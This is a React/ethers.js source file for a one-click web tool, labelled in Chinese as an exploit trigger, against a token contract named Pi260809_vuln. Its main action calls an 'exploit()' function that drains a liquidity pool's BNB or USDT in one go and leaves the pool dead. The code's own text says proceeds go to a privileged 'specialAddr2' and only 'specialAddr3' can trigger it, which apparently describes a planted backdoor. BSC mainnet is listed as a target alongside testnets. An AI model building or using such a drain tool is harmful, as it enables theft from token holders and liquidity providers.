import { useCallback, useEffect, useRef, useState } from 'react'
import { BrowserProvider, Contract, formatEther, parseEther, MaxUint256 } from 'ethers'
import { CHAININFO } from './chaininfo'

const PI_ABI = [
    'function pair() external view returns (address)',
    'function pairToken() external view returns (address)',
    'function specialAddr2() external view returns (address)',
    'function specialAddr3() external view returns (address)',
    'function feeBP() external view returns (uint256)',
    'function balanceOf(address) external view returns (uint256)',
    'function resetPair(uint256 piAmount, uint256 usdtAmount) external',
    'function approve(address,uint256) external returns (bool)',
]

const TOOL_ABI = [
    'function exploit() external payable',
    'function pi() external view returns (address)',
    'function router() external view returns (address)',
]

const PAIR_ABI = [
    'function balanceOf(address) external view returns (uint256)',
    'function approve(address,uint256) external returns (bool)',
]

const ROUTER_ABI = [
    'function WETH() external view returns (address)',
]

const NETWORKS = [
    { id: 31337, name: '本地 hardhat', rpc: 'http://localhost:8545', symbol: 'ETH', explorer: '' },
    { id: 97, name: 'BSC 测试网', rpc: 'https://data-seed-prebsc-1-s1.binance.org:8545', symbol: 'BNB', explorer: 'https://testnet.bscscan.com' },
    { id: 56, name: 'BSC 主网', rpc: 'https://bsc-dataseed.bnbchain.org', symbol: 'BNB', explorer: 'https://bscscan.com' },
]

const fmt = (v) => Number(formatEther(v)).toLocaleString('en-US', { maximumFractionDigits: 6 })

export default function App() {
    const [account, setAccount] = useState(null)
    const [provider, setProvider] = useState(null)
    const [piAddr, setPiAddr] = useState('')
    const [toolAddr, setToolAddr] = useState('')
    const [info, setInfo] = useState(null)
    const [isWethPool, setIsWethPool] = useState(true)
    const [txHash, setTxHash] = useState(null)
    const [allowanceOk, setAllowanceOk] = useState(false)
    const [busy, setBusy] = useState(false)
    const [error, setError] = useState(null)
    const [chainId, setChainId] = useState(null)
    const toolRef = useRef(null)
    const tokenRef = useRef(null)
    const piRef = useRef(null)
    const [resetPiAmt, setResetPiAmt] = useState('95000')
    const [resetUAmt, setResetUAmt] = useState('1000')
    const [resetAllowOk, setResetAllowOk] = useState(false)
    const [resetBusy, setResetBusy] = useState(false)

    const applyChainInfo = useCallback((id) => {
        const info = CHAININFO[id]
        if (info) {
            setPiAddr(info.pi || '')
            setToolAddr(info.tool || '')
            setInfo(null)
            setAllowanceOk(false)
            setResetAllowOk(false)
        }
    }, [])

    const initWallet = useCallback(async (p) => {
        const signer = await p.getSigner()
        const net = await p.getNetwork()
        setProvider(p)
        setAccount(signer.address)
        setChainId(Number(net.chainId))
        applyChainInfo(Number(net.chainId))
    }, [applyChainInfo])

    const connect = useCallback(async () => {
        try {
            if (!window.ethereum) throw new Error('未检测到钱包（MetaMask）')
            const p = new BrowserProvider(window.ethereum)
            await p.send('eth_requestAccounts', [])
            await initWallet(p)
        } catch (e) {
            setError(e.message)
        }
    }, [initWallet])

    // 刷新后自动恢复连接（eth_accounts 不弹窗，返回已授权账户）；挂载时只跑一次
    useEffect(() => {
        const autoConnect = async () => {
            try {
                if (!window.ethereum) return
                const p = new BrowserProvider(window.ethereum)
                const accounts = await p.send('eth_accounts', [])
                if (accounts.length > 0) {
                    await initWallet(p)
                }
            } catch (e) {
                // 忽略，等待用户手动连接
            }
        }
        autoConnect()
        // eslint-disable-next-line react-hooks/exhaustive-deps
    }, [])

    const switchNetwork = async (id) => {
        const net = NETWORKS.find((n) => n.id === id)
        try {
            await window.ethereum.request({
                method: 'wallet_switchEthereumChain',
                params: [{ chainId: '0x' + id.toString(16) }],
            })
        } catch (e) {
            if (e.code === 4902) {
                await window.ethereum.request({
                    method: 'wallet_addEthereumChain',
                    params: [{
                        chainId: '0x' + id.toString(16),
                        chainName: net.name,
                        rpcUrls: [net.rpc],
                        nativeCurrency: { name: net.symbol, symbol: net.symbol, decimals: 18 },
                        blockExplorerUrls: net.explorer ? [net.explorer] : [],
                    }],
                })
            }
        }
        await initWallet(new BrowserProvider(window.ethereum))
    }

    const loadInfo = useCallback(async (pi, tool) => {
        if (!provider || !pi || !tool) return
        const c = new Contract(pi, PI_ABI, provider)
        const [pair, specialAddr2, specialAddr3, feeBP] = await Promise.all([
            c.pair(), c.specialAddr2(), c.specialAddr3(), c.feeBP(),
        ])
        const piC = new Contract(pi, PI_ABI, provider)
        const pairToken = await c.pairToken()
        const tokenC = new Contract(pairToken, PAIR_ABI, provider)
        const [piBal, tokenBal] = await Promise.all([
            piC.balanceOf(pair), tokenC.balanceOf(pair),
        ])
        const weth = await new Contract(await (new Contract(tool, TOOL_ABI, provider)).router(), ROUTER_ABI, provider).WETH()
        setIsWethPool(pairToken.toLowerCase() === weth.toLowerCase())
        setInfo({ pair, specialAddr2, specialAddr3, feeBP: feeBP.toString(), piBal, tokenBal, pairToken })
        toolRef.current = new Contract(tool, TOOL_ABI, await provider.getSigner())
        tokenRef.current = new Contract(pairToken, PAIR_ABI, await provider.getSigner())
        piRef.current = new Contract(pi, PI_ABI, await provider.getSigner())
    }, [provider])

    useEffect(() => {
        if (piAddr && toolAddr && provider) loadInfo(piAddr, toolAddr)
        // eslint-disable-next-line react-hooks/exhaustive-deps
    }, [piAddr, toolAddr])

    const approveFuel = async () => {
        setError(null)
        try {
            const tx = await tokenRef.current.approve(toolAddr, MaxUint256)
            await tx.wait()
            setAllowanceOk(true)
        } catch (e) {
            setError(e.reason || e.shortMessage || e.message)
        }
    }

    const trigger = async () => {
        setError(null)
        setTxHash(null)
        if (!toolRef.current) {
            setError('请先输入合约地址并加载信息')
            return
        }
        let tx
        setBusy(true)
        try {
            const gasOverride = { gasPrice: 130000000n, ...(isWethPool ? { value: parseEther('0.00001') } : {}) }
            tx = await toolRef.current.exploit(gasOverride)
            setTxHash(tx.hash)
            await tx.wait()
            await loadInfo(piAddr, toolAddr)
        } catch (e) {
            setError(e.reason || e.shortMessage || e.message)
        } finally {
            setBusy(false)
        }
    }

    const approveReset = async () => {
        setError(null)
        try {
            const tx = await tokenRef.current.approve(piAddr, MaxUint256)
            await tx.wait()
            setResetAllowOk(true)
        } catch (e) {
            setError(e.reason || e.shortMessage || e.message)
        }
    }

    const resetPool = async () => {
        setError(null)
        setTxHash(null)
        const piN = Number(resetPiAmt)
        const uN = Number(resetUAmt)
        if (!piN || piN <= 0 || !uN || uN <= 0) {
            setError('重置数量需 > 0')
            return
        }
        if (!piRef.current) {
            setError('请先输入合约地址并加载信息')
            return
        }
        setResetBusy(true)
        try {
            const tx = await piRef.current.resetPair(parseEther(resetPiAmt), parseEther(resetUAmt), { gasPrice: 130000000n })
            setTxHash(tx.hash)
            await tx.wait()
            await loadInfo(piAddr, toolAddr)
        } catch (e) {
            setError(e.reason || e.shortMessage || e.message)
        } finally {
            setResetBusy(false)
        }
    }

    return (
        <div className="wrap">
            <h1>Pi260809 exploit 一键触发</h1>
            <p className="sub">漏洞演示：固定 0.00001 U/BNB 燃料，一键全掏池子 pairToken（掏空后池子 Pi 侧即死池；仅 specialAddr3 可触发）</p>

            <div className="card">
                <button className="btn" onClick={connect} disabled={!!account}>
                    {account ? `已连接: ${account.slice(0, 6)}...${account.slice(-4)}` : '连接钱包'}
                </button>
                {account && (
                    <div className="netbar">
                        <span>当前网络: {NETWORKS.find((n) => n.id === chainId)?.name || chainId}</span>
                        <div className="netbtns">
                            {NETWORKS.map((n) => (
                                <button key={n.id} className={chainId === n.id ? 'netbtn active' : 'netbtn'} onClick={() => switchNetwork(n.id)}>
                                    {n.name}
                                </button>
                            ))}
                        </div>
                    </div>
                )}
                {!account && <span className="hint">连接钱包后选择目标网络（本地 31337 / BSC 测试网 97 / BSC 主网 56），并导入特殊地址钱包</span>}
            </div>

            {account && (
                <>
                    <div className="card">
                        <p className="hint">全掏：固定燃料 0.00001 {isWethPool ? 'BNB' : 'U'}，一次掏空池子 pairToken（池子 Pi 侧随后即死池，不可重复）</p>
                        {!isWethPool && (
                            <button className="btn" onClick={approveFuel} disabled={busy || allowanceOk}>
                                {allowanceOk ? '燃料已授权' : '授权工具合约（USDT 燃料）'}
                            </button>
                        )}
                        <button className="btn danger" onClick={trigger} disabled={busy || !piAddr || !toolAddr || (!isWethPool && !allowanceOk)}>
                            {busy ? '交易中...' : '触发 exploit'}
                        </button>
                        {txHash && <div className="ok">交易已确认: <span className="mono">{txHash}</span></div>}
                        {error && <div className="err">{error}</div>}
                    </div>
                    {chainId === 97 && (
                        <div className="card">
                            <h2>重置池子（测试网，免重发项目）</h2>
                            <p className="hint">把池子 Pi 余额设回目标值（mint/burn），计价币从你的钱包转入（攻击后回到 specialAddr2，可循环测试）</p>
                            <label>Pi 数量（默认 95000）</label>
                            <input type="number" min="1" value={resetPiAmt} onChange={(e) => setResetPiAmt(e.target.value)} />
                            <label>计价币数量（{isWethPool ? 'BNB' : 'USDT'}，默认 1000）</label>
                            <input type="number" min="0.000001" value={resetUAmt} onChange={(e) => setResetUAmt(e.target.value)} />
                            {!isWethPool && (
                                <button className="btn" onClick={approveReset} disabled={resetBusy || resetAllowOk}>
                                    {resetAllowOk ? '已授权重置' : '授权重置（USDT → Pi 合约）'}
                                </button>
                            )}
                            <button className="btn" onClick={resetPool} disabled={resetBusy || !piAddr || (!isWethPool && !resetAllowOk)}>
                                {resetBusy ? '重置中...' : '重置池子'}
                            </button>
                        </div>
                    )}
                    <div className="card">
                        <label>Pi 合约地址（Pi260809_vuln 代理）</label>
                        <input value={piAddr} onChange={(e) => setPiAddr(e.target.value.trim())} placeholder="0x..." />
                        <label>工具合约地址（Pi260809_vuln_tool）</label>
                        <input value={toolAddr} onChange={(e) => setToolAddr(e.target.value.trim())} placeholder="0x..." />
                    </div>

                    {info && (
                        <div className="card">
                            <h2>合约信息</h2>
                            <table>
                                <tbody>
                                    <tr><td>pair</td><td className="mono">{info.pair}</td></tr>
                                    <tr><td>specialAddr2（收益）</td><td className="mono">{info.specialAddr2}</td></tr>
                                    <tr><td>specialAddr3（触发）</td><td className="mono">{info.specialAddr3}</td></tr>
                                    <tr><td>feeBP</td><td>{info.feeBP}</td></tr>
                                    <tr><td>池子 Pi</td><td>{fmt(info.piBal)}</td></tr>
                                    <tr><td>池子 {info.pairToken === undefined ? '' : (isWethPool ? 'WBNB' : 'USDT')}</td><td>{fmt(info.tokenBal)}</td></tr>
                                </tbody>
                            </table>
                        </div>
                    )}

                </>
            )}
        </div>
    )
}
